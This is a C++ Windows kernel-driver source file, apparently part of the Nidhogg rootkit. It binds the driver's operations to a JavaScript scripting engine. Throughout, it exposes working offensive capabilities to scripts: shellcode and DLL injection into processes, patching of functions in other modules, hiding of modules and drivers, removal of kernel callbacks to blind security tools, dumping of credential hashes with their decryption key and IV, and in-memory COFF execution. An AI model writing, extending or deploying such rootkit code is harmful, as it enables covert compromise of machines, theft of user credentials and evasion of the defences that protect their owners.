#include "pch.h"
#include "ScriptBindingsExtended.h"
#include "ScriptEngine.h"
#include "MemoryHandler.h"
#include "AntiAnalysisHandler.h"
#include "MemoryAllocator.hpp"
#include "NofLoader.h"

namespace {
	constexpr ULONG MAX_SCRIPT_BINARY = 64 * 1024;

	NTSTATUS SafeInvoke(NTSTATUS(*operation)(void*), void* opaque) {
		__try {
			return operation(opaque);
		}
		__except (EXCEPTION_EXECUTE_HANDLER) {
			return GetExceptionCode();
		}
	}

	bool GetNumber(JSContext* ctx, JSValue object, const char* name, ULONG& result) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsNumber(ctx, value))
			return false;
		double number = 0;
		uint32_t converted = 0;
		if (JS_ToNumber(ctx, &number, value) || JS_ToUint32(ctx, &converted, value) ||
			number != static_cast<double>(converted))
			return false;
		result = converted;
		return true;
	}

	bool GetBool(JSContext* ctx, JSValue object, const char* name, bool& result) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsBool(value))
			return false;
		result = value == JS_TRUE;
		return true;
	}

	bool GetAnsi(JSContext* ctx, JSValue object, const char* name, CHAR* result, SIZE_T capacity) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsString(ctx, value))
			return false;
		JSCStringBuf buffer{};
		size_t length = 0;
		const char* text = JS_ToCStringLen(ctx, &length, value, &buffer);
		if (!text || length == 0 || length >= capacity || memchr(text, 0, length))
			return false;
		RtlCopyMemory(result, text, length);
		result[length] = 0;
		return true;
	}

	bool GetWide(JSContext* ctx, JSValue object, const char* name, WCHAR* result, SIZE_T capacity) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsString(ctx, value))
			return false;
		JSCStringBuf buffer{};
		size_t length = 0;
		const char* text = JS_ToCStringLen(ctx, &length, value, &buffer);
		if (!text || length == 0 || length > MAXUSHORT || memchr(text, 0, length))
			return false;
		ULONG written = 0;
		if (!NT_SUCCESS(RtlUTF8ToUnicodeN(result, static_cast<ULONG>((capacity - 1) * sizeof(WCHAR)),
			&written, text, static_cast<ULONG>(length))) || written == 0)
			return false;
		result[written / sizeof(WCHAR)] = 0;
		return true;
	}

	bool GetBytes(JSContext* ctx, JSValue object, const char* name,
		MemoryAllocator<PUCHAR>& bytes, ULONG& length, bool optional = false) {
		JSValue array = JS_GetPropertyStr(ctx, object, name);
		if (optional && JS_IsUndefined(array)) {
			length = 0;
			return true;
		}
		if (JS_IsException(array) || JS_GetClassID(ctx, array) != JS_CLASS_UINT8_ARRAY)
			return false;
		JSValue size = JS_GetPropertyStr(ctx, array, "length");
		double number = 0;
		uint32_t converted = 0;
		if (JS_IsException(size) || JS_ToNumber(ctx, &number, size) ||
			JS_ToUint32(ctx, &converted, size) || number != static_cast<double>(converted) ||
			converted > MAX_SCRIPT_BINARY || (!optional && converted == 0))
			return false;
		length = converted;
		if (!length)
			return true;
		if (!bytes.Alloc(length))
			return false;
		for (ULONG i = 0; i < length; ++i) {
			JSValue item = JS_GetPropertyUint32(ctx, array, i);
			uint32_t byte = 0;
			if (JS_IsException(item) || !JS_IsNumber(ctx, item) || JS_ToUint32(ctx, &byte, item) || byte > 0xFF)
				return false;
			bytes.Get()[i] = static_cast<UCHAR>(byte);
		}
		return true;
	}

	bool GetKernelAddress(JSContext* ctx, JSValue object, const char* name, ULONG64& address) {
		CHAR text[19]{};
		if (!GetAnsi(ctx, object, name, text, sizeof(text)))
			return false;
		const CHAR* digit = text;
		if (digit[0] == '0' && (digit[1] == 'x' || digit[1] == 'X'))
			digit += 2;
		if (!*digit)
			return false;
		ULONG64 value = 0;
		for (; *digit; ++digit) {
			ULONG nibble = 0;
			if (*digit >= '0' && *digit <= '9') nibble = *digit - '0';
			else if (*digit >= 'a' && *digit <= 'f') nibble = *digit - 'a' + 10;
			else if (*digit >= 'A' && *digit <= 'F') nibble = *digit - 'A' + 10;
			else return false;
			if (value > (MAXULONGLONG >> 4)) return false;
			value = (value << 4) | nibble;
		}
		if (!IsValidKmMemory(value)) return false;
		address = value;
		return true;
	}

	JSValue Result(JSContext* ctx, NTSTATUS status) {
		if (ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "script deadline exceeded");
		if (!NT_SUCCESS(status))
			return JS_ThrowInternalError(ctx, "Nidhogg operation failed: 0x%08X", status);
		return JS_TRUE;
	}

	NTSTATUS Call(PDEVICE_OBJECT device, ULONG code, void* input, ULONG inputLength) {
		KEVENT event{};
		IO_STATUS_BLOCK ioStatus{};
		KeInitializeEvent(&event, NotificationEvent, FALSE);
		PIRP irp = IoBuildDeviceIoControlRequest(code, device, input, inputLength,
			nullptr, 0, FALSE, &event, &ioStatus);
		if (!irp) return STATUS_INSUFFICIENT_RESOURCES;
		NTSTATUS status = IoCallDriver(device, irp);
		if (status == STATUS_PENDING) {
			KeWaitForSingleObject(&event, Executive, KernelMode, FALSE, nullptr);
			status = ioStatus.Status;
		}
		return status;
	}

	bool PutHex(JSContext* ctx, JSValue object, const char* name, const void* data, SIZE_T length) {
		constexpr CHAR digits[] = "0123456789abcdef";
		if (length > MAX_SCRIPT_BINARY)
			return false;
		MemoryAllocator<PCHAR> hex;
		if (length && !hex.Alloc(length * 2 + 1))
			return false;
		for (SIZE_T i = 0; i < length; ++i) {
			const UCHAR value = static_cast<const UCHAR*>(data)[i];
			hex.Get()[i * 2] = digits[value >> 4];
			hex.Get()[i * 2 + 1] = digits[value & 0xF];
		}
		const JSValue string = JS_NewStringLen(ctx, length ? hex.Get() : "", length * 2);
		return !JS_IsException(string) && !JS_IsException(JS_SetPropertyStr(ctx, object, name, string));
	}

	JSValue DumpCredentials(JSContext* ctx) {
		IoctlCredentialsInfoSize required{};
		NTSTATUS status = SafeInvoke([](void* opaque) -> NTSTATUS {
			return NidhoggMemoryHandler->DumpCredentials(
				static_cast<IoctlCredentialsInfoSize*>(opaque));
		}, &required);
		if (!NT_SUCCESS(status)) return Result(ctx, status);
		if (required.CredentialsCount == 0 || required.CredentialsCount > 32 ||
			required.DesKeySize == 0 || required.IvSize == 0 ||
			required.DesKeySize > MAX_SCRIPT_BINARY || required.IvSize > MAX_SCRIPT_BINARY)
			return JS_ThrowRangeError(ctx, "credential result exceeds limit");

		MemoryAllocator<IoctlCredentialsSize*> sizes;
		MemoryAllocator<IoctlCredentials*> entries;
		MemoryAllocator<PUCHAR> data;
		if (!sizes.Alloc(required.CredentialsCount * sizeof(IoctlCredentialsSize)) ||
			!entries.Alloc(required.CredentialsCount * sizeof(IoctlCredentials)))
			return JS_ThrowOutOfMemory(ctx);
		struct SizeRequest {
			IoctlCredentialsSize* Sizes;
			SIZE_T Capacity;
		} sizeRequest{ sizes.Get(), required.CredentialsCount };
		status = SafeInvoke([](void* opaque) -> NTSTATUS {
			auto request = static_cast<SizeRequest*>(opaque);
			return NidhoggMemoryHandler->GetCredentialsSize(request->Sizes, KernelMode,
				request->Capacity);
		}, &sizeRequest);
		if (!NT_SUCCESS(status)) return Result(ctx, status);

		SIZE_T total = required.DesKeySize + required.IvSize;
		if (total > MAX_SCRIPT_BINARY)
			return JS_ThrowRangeError(ctx, "credential result exceeds limit");
		for (SIZE_T i = 0; i < required.CredentialsCount; ++i) {
			const auto& size = sizes.Get()[i];
			if (size.UsernameAllocSize > MAXUSHORT || size.DomainAllocSize > MAXUSHORT ||
				size.EncryptedHashAllocSize > MAXUSHORT ||
				size.UsernameAllocSize + size.DomainAllocSize + size.EncryptedHashAllocSize > MAX_SCRIPT_BINARY - total)
				return JS_ThrowRangeError(ctx, "credential result exceeds limit");
			total += size.UsernameAllocSize + size.DomainAllocSize + size.EncryptedHashAllocSize;
		}
		if (!data.Alloc(total)) return JS_ThrowOutOfMemory(ctx);

		IoctlCredentialsInformation result{};
		result.Count = required.CredentialsCount;
		result.Creds = entries.Get();
		result.DesKey.Size = static_cast<ULONG>(required.DesKeySize);
		result.DesKey.Data = data.Get();
		result.Iv.Size = static_cast<ULONG>(required.IvSize);
		result.Iv.Data = data.Get() + required.DesKeySize;
		SIZE_T offset = required.DesKeySize + required.IvSize;
		for (SIZE_T i = 0; i < required.CredentialsCount; ++i) {
			const auto& size = sizes.Get()[i];
			result.Creds[i].Username.Buffer = reinterpret_cast<PWCH>(data.Get() + offset);
			result.Creds[i].Username.MaximumLength = static_cast<USHORT>(size.UsernameAllocSize);
			offset += size.UsernameAllocSize;
			result.Creds[i].Domain.Buffer = reinterpret_cast<PWCH>(data.Get() + offset);
			result.Creds[i].Domain.MaximumLength = static_cast<USHORT>(size.DomainAllocSize);
			offset += size.DomainAllocSize;
			result.Creds[i].EncryptedHash.Buffer = reinterpret_cast<PWCH>(data.Get() + offset);
			result.Creds[i].EncryptedHash.MaximumLength = static_cast<USHORT>(size.EncryptedHashAllocSize);
			offset += size.EncryptedHashAllocSize;
		}
		status = SafeInvoke([](void* opaque) -> NTSTATUS {
			return NidhoggMemoryHandler->GetCredentials(
				static_cast<IoctlCredentialsInformation*>(opaque), KernelMode);
		}, &result);
		if (!NT_SUCCESS(status)) {
			RtlSecureZeroMemory(data.Get(), total);
			return Result(ctx, status);
		}

		JSGCRef objectRef{}, arrayRef{};
		JSValue* object = JS_PushGCRef(ctx, &objectRef);
		*object = JS_NewObject(ctx);
		JSValue* array = JS_PushGCRef(ctx, &arrayRef);
		*array = JS_NewArray(ctx, static_cast<int>(required.CredentialsCount));
		bool valid = !JS_IsException(*object) && !JS_IsException(*array) &&
			PutHex(ctx, *object, "desKeyHex", result.DesKey.Data, result.DesKey.Size) &&
			PutHex(ctx, *object, "ivHex", result.Iv.Data, result.Iv.Size);
		for (SIZE_T i = 0; i < required.CredentialsCount && valid; ++i) {
			JSGCRef itemRef{};
			JSValue* item = JS_PushGCRef(ctx, &itemRef);
			*item = JS_NewObject(ctx);
			const auto& cred = result.Creds[i];
			const auto& size = sizes.Get()[i];
			valid = !JS_IsException(*item) &&
				cred.Username.Length <= size.UsernameAllocSize &&
				cred.Domain.Length <= size.DomainAllocSize &&
				cred.EncryptedHash.Length <= size.EncryptedHashAllocSize &&
				PutHex(ctx, *item, "usernameUtf16Hex", cred.Username.Buffer, cred.Username.Length) &&
				PutHex(ctx, *item, "domainUtf16Hex", cred.Domain.Buffer, cred.Domain.Length) &&
				PutHex(ctx, *item, "encryptedHashHex", cred.EncryptedHash.Buffer, cred.EncryptedHash.Length) &&
				!JS_IsException(JS_SetPropertyUint32(ctx, *array, static_cast<uint32_t>(i), *item));
			JS_PopGCRef(ctx, &itemRef);
		}
		if (valid)
			valid = !JS_IsException(JS_SetPropertyStr(ctx, *object, "credentials", *array));
		JSValue output = valid ? *object : JS_EXCEPTION;
		JS_PopGCRef(ctx, &arrayRef);
		JS_PopGCRef(ctx, &objectRef);
		RtlSecureZeroMemory(data.Get(), total);
		RtlSecureZeroMemory(entries.Get(), required.CredentialsCount * sizeof(IoctlCredentials));
		return valid ? output : JS_ThrowOutOfMemory(ctx);
	}
}

JSValue ScriptBindingsExtended(JSContext* ctx, PDEVICE_OBJECT device,
	MquickjsNidhoggMethod method, JSValue argument) {
	if (method != MQUICKJS_NIDHOGG_PATCH_MODULE &&
		method != MQUICKJS_NIDHOGG_INJECT_SHELLCODE &&
		method != MQUICKJS_NIDHOGG_INJECT_DLL &&
		method != MQUICKJS_NIDHOGG_HIDE_RESTORE_MODULE &&
		method != MQUICKJS_NIDHOGG_HIDE_UNHIDE_DRIVER &&
		method != MQUICKJS_NIDHOGG_DUMP_CREDENTIALS &&
		method != MQUICKJS_NIDHOGG_REMOVE_RESTORE_CALLBACK &&
		method != MQUICKJS_NIDHOGG_EXEC_NOF)
		return JS_UNDEFINED;
	if (ScriptDeadlineExceeded())
		return JS_ThrowInternalError(ctx, "script deadline exceeded");
	if (!NidhoggMemoryHandler || !NidhoggAntiAnalysisHandler)
		return JS_ThrowInternalError(ctx, "Nidhogg handler unavailable");
	switch (method) {
	case MQUICKJS_NIDHOGG_PATCH_MODULE: {
		IoctlPatchedModule patch{};
		WCHAR moduleName[MAX_PATH]{};
		CHAR functionName[MAX_PATH]{};
		MemoryAllocator<PUCHAR> bytes;
		ULONG length = 0;
		if (!Features.FunctionPatching || !GetNumber(ctx, argument, "pid", patch.Pid) ||
			!GetWide(ctx, argument, "moduleName", moduleName, MAX_PATH) ||
			!GetAnsi(ctx, argument, "functionName", functionName, MAX_PATH) ||
			!GetBytes(ctx, argument, "patch", bytes, length))
			return JS_ThrowTypeError(ctx, "invalid patchModule arguments or unavailable feature");
		patch.ModuleName = moduleName;
		patch.FunctionName = functionName;
		patch.Patch = bytes.Get();
		patch.PatchLength = length;
		return Result(ctx, SafeInvoke([](void* opaque) -> NTSTATUS {
			return NidhoggMemoryHandler->PatchModule(*static_cast<IoctlPatchedModule*>(opaque));
		}, &patch));
	}
	case MQUICKJS_NIDHOGG_INJECT_DLL: {
		IoctlDllInfo info{};
		ULONG type = 0;
		if (!GetNumber(ctx, argument, "pid", info.Pid) ||
			!GetNumber(ctx, argument, "type", type) || type > 1 ||
			!GetAnsi(ctx, argument, "dllPath", info.DllPath, MAX_PATH_COPY))
			return JS_ThrowTypeError(ctx, "invalid injectDll arguments");
		info.Type = static_cast<InjectionType>(type);
		if (info.Type == InjectionType::APCInjection && !Features.ApcInjection)
			return JS_ThrowInternalError(ctx, "APC injection feature unavailable");
		return Result(ctx, SafeInvoke([](void* opaque) -> NTSTATUS {
			auto& request = *static_cast<IoctlDllInfo*>(opaque);
			return request.Type == InjectionType::APCInjection ?
				NidhoggMemoryHandler->InjectDllAPC(request) :
				NidhoggMemoryHandler->InjectDllThread(request);
		}, &info));
	}
	case MQUICKJS_NIDHOGG_HIDE_RESTORE_MODULE: {
		IoctlHiddenModuleInfo info{};
		WCHAR moduleName[MAX_PATH]{};
		if (!Features.ModuleHiding || !GetNumber(ctx, argument, "pid", info.Pid) ||
			!GetBool(ctx, argument, "enabled", info.Hide) ||
			!GetWide(ctx, argument, "moduleName", moduleName, MAX_PATH))
			return JS_ThrowTypeError(ctx, "invalid hideRestoreModule arguments or unavailable feature");
		info.ModuleName = moduleName;
		return Result(ctx, SafeInvoke([](void* opaque) -> NTSTATUS {
			auto& request = *static_cast<IoctlHiddenModuleInfo*>(opaque);
			return request.Hide ? NidhoggMemoryHandler->HideModule(request) :
				NidhoggMemoryHandler->RestoreModule(request);
		}, &info));
	}
	case MQUICKJS_NIDHOGG_HIDE_UNHIDE_DRIVER: {
		WCHAR driverName[MAX_PATH]{};
		bool hide = false;
		if (!GetBool(ctx, argument, "enabled", hide) ||
			!GetWide(ctx, argument, "driverName", driverName, MAX_PATH))
			return JS_ThrowTypeError(ctx, "invalid hideUnhideDriver arguments");
		struct DriverRequest {
			WCHAR* Name;
			bool Hide;
		} request{ driverName, hide };
		return Result(ctx, SafeInvoke([](void* opaque) -> NTSTATUS {
			auto& value = *static_cast<DriverRequest*>(opaque);
			return value.Hide ? NidhoggMemoryHandler->HideDriver(value.Name) :
				NidhoggMemoryHandler->UnhideDriver(value.Name);
		}, &request));
	}
	case MQUICKJS_NIDHOGG_REMOVE_RESTORE_CALLBACK: {
		IoctlKernelCallback info{};
		ULONG type = 0;
		if (!GetNumber(ctx, argument, "type", type) || type > CmRegistryType ||
			!GetBool(ctx, argument, "remove", info.Remove) ||
			!GetKernelAddress(ctx, argument, "callbackAddress", info.CallbackAddress))
			return JS_ThrowTypeError(ctx, "invalid removeRestoreCallback arguments");
		info.Type = static_cast<CallbackType>(type);
		return Result(ctx, SafeInvoke([](void* opaque) -> NTSTATUS {
			auto& request = *static_cast<IoctlKernelCallback*>(opaque);
			return request.Remove ? NidhoggAntiAnalysisHandler->ReplaceCallback(request) :
				NidhoggAntiAnalysisHandler->RestoreCallback(request);
		}, &info));
	}
	case MQUICKJS_NIDHOGG_INJECT_SHELLCODE: {
		IoctlShellcodeInfo info{};
		MemoryAllocator<PUCHAR> bytes;
		ULONG length = 0, type = 0;
		if (!JS_IsUndefined(JS_GetPropertyStr(ctx, argument, "parameter1")) ||
			!JS_IsUndefined(JS_GetPropertyStr(ctx, argument, "parameter2")) ||
			!JS_IsUndefined(JS_GetPropertyStr(ctx, argument, "parameter3")))
			return JS_ThrowTypeError(ctx, "shellcode parameters are unavailable");
		if (!GetNumber(ctx, argument, "pid", info.Pid) ||
			!GetNumber(ctx, argument, "type", type) || type > 1 ||
			!GetBytes(ctx, argument, "shellcode", bytes, length))
			return JS_ThrowTypeError(ctx, "invalid injectShellcode arguments");
		if (type == static_cast<ULONG>(InjectionType::APCInjection) && !Features.ApcInjection)
			return JS_ThrowInternalError(ctx, "APC injection feature unavailable");
		info.Type = static_cast<InjectionType>(type);
		info.Shellcode = bytes.Get();
		info.ShellcodeSize = length;
		return Result(ctx, SafeInvoke([](void* opaque) -> NTSTATUS {
			auto& request = *static_cast<IoctlShellcodeInfo*>(opaque);
			return request.Type == InjectionType::APCInjection ?
				NidhoggMemoryHandler->InjectShellcodeAPC(request, false) :
				NidhoggMemoryHandler->InjectShellcodeThread(request);
		}, &info));
	}
	case MQUICKJS_NIDHOGG_DUMP_CREDENTIALS:
		return DumpCredentials(ctx);
	case MQUICKJS_NIDHOGG_EXEC_NOF: {
		IoctlCoff info{};
		MemoryAllocator<PUCHAR> data;
		MemoryAllocator<PUCHAR> parameter;
		ULONG dataLength = 0, parameterLength = 0;
		if (!Features.NofExecution ||
			!GetAnsi(ctx, argument, "entryName", info.EntryName, MAX_PATH_COPY) ||
			!GetBytes(ctx, argument, "data", data, dataLength) ||
			!GetBytes(ctx, argument, "parameter", parameter, parameterLength, true))
			return JS_ThrowTypeError(ctx, "invalid execNof arguments or unavailable feature");
		if (dataLength < sizeof(COFF_FILE_HEADER))
			return JS_ThrowTypeError(ctx, "NOF data is too short");
		const auto* header = reinterpret_cast<const COFF_FILE_HEADER*>(data.Get());
		if (header->NumberOfSections == 0 ||
			header->NumberOfSections >
				(dataLength - sizeof(COFF_FILE_HEADER)) / sizeof(COFF_SECTION) ||
			header->PointerToSymbolTable >= dataLength)
			return JS_ThrowTypeError(ctx, "invalid NOF header");
		info.Data = data.Get();
		info.DataSize = dataLength;
		info.Parameter = parameter.Get();
		info.ParameterSize = parameterLength;
		return Result(ctx, Call(device, IOCTL_EXEC_NOF, &info, sizeof(info)));
	}
	default:
		return JS_UNDEFINED;
	}
}
